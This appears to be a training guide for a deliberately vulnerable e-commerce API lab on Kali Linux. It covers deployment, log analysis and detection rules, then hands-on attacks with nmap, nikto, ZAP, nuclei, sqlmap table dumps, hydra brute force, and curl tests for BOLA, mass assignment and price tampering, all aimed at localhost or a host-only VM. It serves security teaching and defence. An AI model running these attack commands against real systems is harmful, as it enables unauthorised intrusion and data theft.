# Kali Linux: deploy, scan, detect

Scan only this lab, or systems you have written permission to test.

## 1. Choose a setup

| Setup | How | Good for |
|---|---|---|
| A. Single machine | App and tools both on Kali, bound to 127.0.0.1 | Starting out. Safest. |
| B. Two VMs | App on one VM, Kali attacks from another over a **host-only** network | Realistic source IPs, firewall and fail2ban practice |

Never use a bridged or public interface for vulnerable mode.

## 2. Copy the project to Kali

Use a VM shared folder, USB, or SSH. For SSH, on Kali:

```bash
sudo systemctl start ssh
ip -4 addr
```

Then on Windows (PowerShell), replacing the IP address:

```powershell
scp -r D:\ClaudeProjects\log-analysis-ecommerce kali@192.168.56.10:~/lab-shop
```

## 3. Install and run

```bash
sudo apt update
sudo apt install -y python3-venv jq curl nmap nikto zaproxy sqlmap ffuf hydra nuclei dirb goaccess lnav burpsuite

cd ~/lab-shop
python3 -m venv .venv          # Kali blocks system-wide pip installs, so use a venv
source .venv/bin/activate
pip install -r requirements.txt
python -m unittest discover -s tests -v
python run.py
```

The app is now on http://127.0.0.1:5000. Leave this terminal open and use a second one.

**Setup B** (replace with the app VM's host-only address):

```bash
SHOP_HOST=192.168.56.10 LAB_ALLOW_REMOTE=1 python run.py
```

**Reset the lab** (stop the app first, run inside `~/lab-shop`). Scans change data and fill logs:

```bash
rm -rf ./data ./logs
```

### Optional: run as a service

```bash
sudo useradd --system --home /opt/lab-shop --shell /usr/sbin/nologin labshop
sudo mkdir -p /opt/lab-shop
sudo cp -r run.py requirements.txt shop tools /opt/lab-shop/
sudo python3 -m venv /opt/lab-shop/.venv
sudo /opt/lab-shop/.venv/bin/pip install -r /opt/lab-shop/requirements.txt
sudo mkdir -p /opt/lab-shop/data /opt/lab-shop/logs
sudo chown labshop: /opt/lab-shop/data /opt/lab-shop/logs

sudo tee /etc/systemd/system/lab-shop.service >/dev/null <<'EOF'
[Unit]
Description=Lab Shop (security training)
After=network.target

[Service]
User=labshop
WorkingDirectory=/opt/lab-shop
Environment=SHOP_MODE=vulnerable
Environment=SHOP_HOST=127.0.0.1
ExecStart=/opt/lab-shop/.venv/bin/python run.py
NoNewPrivileges=true
ProtectSystem=strict
ProtectHome=true
PrivateTmp=true
ReadWritePaths=/opt/lab-shop/data /opt/lab-shop/logs

[Install]
WantedBy=multi-user.target
EOF

sudo systemctl daemon-reload
sudo systemctl start lab-shop
```

`start` (not `enable`) keeps the vulnerable app from coming back after a reboot.
Logs are then in `/opt/lab-shop/logs`.

## 4. First pass: the built-in simulator

```bash
python tools/attack_sim.py                                  # API test results
python tools/log_analyzer.py --json reports/alerts.json     # what the logs show
```

Vulnerable mode should report 10 of 10 checks vulnerable, secure mode 0 of 10.

---

# Part 1: Log analysis and threat detection

## Log files

| File | Content |
|---|---|
| logs/access.log | Every request (JSON): IP, path, query, body, status, user agent, duration, user_id |
| logs/security.log | Events (JSON): login_failed, object_owner_mismatch, price tampering and so on |
| logs/access_combined.log | Apache combined format for standard tools |

Each response has an `X-Request-ID` header that matches `request_id` in the logs.

## Watch live

```bash
tail -F logs/security.log | jq --unbuffered -c 'select(.severity=="high" or .severity=="critical")'
```

## Hunt with jq and grep

```bash
# Busiest source IPs
jq -r '.src_ip' logs/access.log | sort | uniq -c | sort -rn | head

# User agents (spot scanners)
jq -r '.user_agent' logs/access.log | sort | uniq -c | sort -rn | head

# Status code spread (many 401, 404 or 500 is a warning sign)
jq -r '.status' logs/access.log | sort | uniq -c | sort -rn

# Failed logins by IP and username (brute force, credential stuffing)
jq -r 'select(.event=="login_failed") | [.src_ip,.username] | @tsv' logs/security.log | sort | uniq -c | sort -rn

# Which accounts logged in successfully, and from where
jq -r 'select(.event=="login_success") | [.ts,.src_ip,.username] | @tsv' logs/security.log

# Access to other users' objects
jq -c 'select(.event=="object_owner_mismatch")' logs/security.log

# SQL injection strings
grep -iE "union(\+|%20| )+(all(\+|%20| )+)?select|sqlite_(master|schema)|%27" logs/access.log

# Follow one request across both logs
cat logs/access.log logs/security.log | jq -c 'select(.request_id=="PUT_ID_HERE")'
```

## Reports and viewers

```bash
mkdir -p reports
goaccess logs/access_combined.log --log-format=COMBINED -o reports/goaccess.html
lnav logs/access_combined.log
```

## Investigation method

1. **Detect:** run `log_analyzer.py` and note critical and high alerts.
2. **Scope:** filter both logs by that source IP and time window.
3. **Confirm impact:** check status codes and `allowed` / `accepted` fields. An attempt is not a breach.
4. **Timeline:** recon, then enumeration, then credential attack, then access, then data taken.
5. **Respond:** block the source, reset affected passwords, delete tokens, fix the code.
6. **Report:** evidence (request IDs), impact, root cause, fix.

Questions to answer after a simulator run: Which account was compromised? Which
users' data was read? What did the SQL injection extract? Which order was underpriced?

## Analyzer rules and their limits

Rules and thresholds are in `tools/log_analyzer.py`. They are simple on purpose:

- Signatures can be evaded by rewording or extra encoding.
- Everything is grouped by IP, so rotating IPs avoids the thresholds.
- Slow attacks stay under the 60 second windows.
- ZAP and nuclei normally send browser-like user agents, so do not rely on that rule.

Exercise: evade a rule, then improve it and add a test in `tests/test_app.py`.

## Optional: fail2ban (setup B only; it ignores local addresses)

```bash
sudo apt install -y fail2ban
sudo tee /etc/fail2ban/filter.d/lab-shop.conf >/dev/null <<'EOF'
[Definition]
failregex = ^<HOST> - - \[.*\] "POST /(api/v1/auth/)?login HTTP/1\.1" (401|429)
EOF
sudo tee /etc/fail2ban/jail.d/lab-shop.local >/dev/null <<'EOF'
[lab-shop]
enabled = true
filter = lab-shop
logpath = /opt/lab-shop/logs/access_combined.log
backend = polling
port = 5000
maxretry = 5
findtime = 60
bantime = 300
EOF
sudo systemctl restart fail2ban
sudo fail2ban-client status lab-shop
```

Adjust `logpath` if you are not running the app as a service. Run these on the app VM.

---

# Part 2: API security testing

For setup B, replace `127.0.0.1` with the app VM's address in every command.

```bash
export T=http://127.0.0.1:5000
mkdir -p reports
```

## 2.1 Reconnaissance

```bash
nmap -sV -p 5000 --script http-methods,http-security-headers,http-enum 127.0.0.1
curl -s $T/api/openapi.json | jq '.paths | keys'
curl -si $T/api/v1/products | head -20
ffuf -u $T/api/v1/FUZZ -w /usr/share/wordlists/dirb/common.txt -mc 200,201,401,403,405
```

## 2.2 Automated scans

```bash
nikto -h $T -o reports/nikto.html -Format htm
zaproxy -cmd -quickurl $T -quickout "$PWD/reports/zap-quick.html" -quickprogress
nuclei -u $T -o reports/nuclei.txt
```

A quick scan only crawls the web pages. **For the API, import the specification into ZAP:**

1. Start `zaproxy`. Choose Import, then Import an OpenAPI definition.
2. URL: `http://127.0.0.1:5000/api/openapi.json`.
3. Get a token (command in 2.3). In Options, then Replacer, add a request header rule:
   `Authorization` = `Bearer <token>`.
4. Right-click the site, then Attack, then Active Scan.
5. Report menu, then Generate Report.

Scanners find injection and header problems well. They usually **miss** BOLA, BFLA,
mass assignment and price tampering, because they do not know who owns what.
Test those by hand.

## 2.3 Manual tests (OWASP API Top 10)

```bash
TOKEN=$(curl -s $T/api/v1/auth/login -H 'Content-Type: application/json' \
  -d '{"username":"alice","password":"alice123"}' | jq -r .token)
AUTH="Authorization: Bearer $TOKEN"
```

| Test | Command | Secure result |
|---|---|---|
| API1 BOLA: Bob's order | `curl -si $T/api/v1/orders/2 -H "$AUTH"` | 404 |
| API1/3 profile and hash | `curl -si $T/api/v1/users/1 -H "$AUTH"` | 404 |
| API5 admin function | `curl -si $T/api/v1/admin/users -H "$AUTH"` | 403 |
| API3 mass assignment | `curl -si -X PUT $T/api/v1/users/me -H "$AUTH" -H 'Content-Type: application/json' -d '{"role":"admin"}'` | role stays customer |
| API6 negative quantity | `curl -si $T/api/v1/cart -H "$AUTH" -H 'Content-Type: application/json' -d '{"product_id":1,"quantity":-5}'` | 400 |
| API6 price tampering (needs an item in the cart) | `curl -si $T/api/v1/orders -H "$AUTH" -H 'Content-Type: application/json' -d '{"address":"1 Test Road","total":0.01}'` | real total charged |
| API2 no token | `curl -si $T/api/v1/orders` | 401 |
| API8 CORS | `curl -si $T/api/v1/products -H 'Origin: http://evil.example' \| grep -i access-control` | no header |

Run the BOLA and admin tests **before** the mass assignment test. Once alice is
promoted to admin, those requests are legitimate. Reset the lab afterwards.

## 2.4 SQL injection with sqlmap

```bash
sqlmap -u "$T/api/v1/products?q=Phone" -p q --dbms=SQLite --batch --tables
sqlmap -u "$T/api/v1/products?q=Phone" -p q --dbms=SQLite --batch -T users --dump
```

## 2.5 Brute force with hydra

```bash
printf '%s\n' 123456 password qwerty letmein welcome admin admin123 > reports/words.txt
hydra -l admin -P reports/words.txt -s 5000 -t 4 127.0.0.1 http-post-form \
  '/api/v1/auth/login:{"username"\:"^USER^","password"\:"^PASS^"}:S=token:H=Content-Type\: application/json'
```

In secure mode the account is throttled after 5 failures (HTTP 429).

## 2.6 Burp Suite

Start `burpsuite`, open Proxy, then Open browser, and browse the shop. Send API
requests to **Repeater** to change IDs and fields, or to **Intruder** to walk
`/api/v1/orders/§1§`.

---

# Part 3: Close the loop

1. Reset the lab, run in `vulnerable` mode, attack, analyze, and save the results.
2. Reset, then run `SHOP_MODE=secure python run.py`.
3. Repeat the same attacks and compare.
4. For each finding, read the `VULNERABLE` line and the fix beside it in `shop/`.

| For each finding, record |
|---|
| Title and OWASP category |
| Severity and business impact |
| Request and response used as proof |
| Log evidence (request ID, alert rule). Was it detected? |
| Root cause, fix, retest result |

Secure mode fixes the listed flaws but is still a training app: it has no TLS,
uses Flask's development server and keeps rate limits in memory. Do not put it on
the internet.
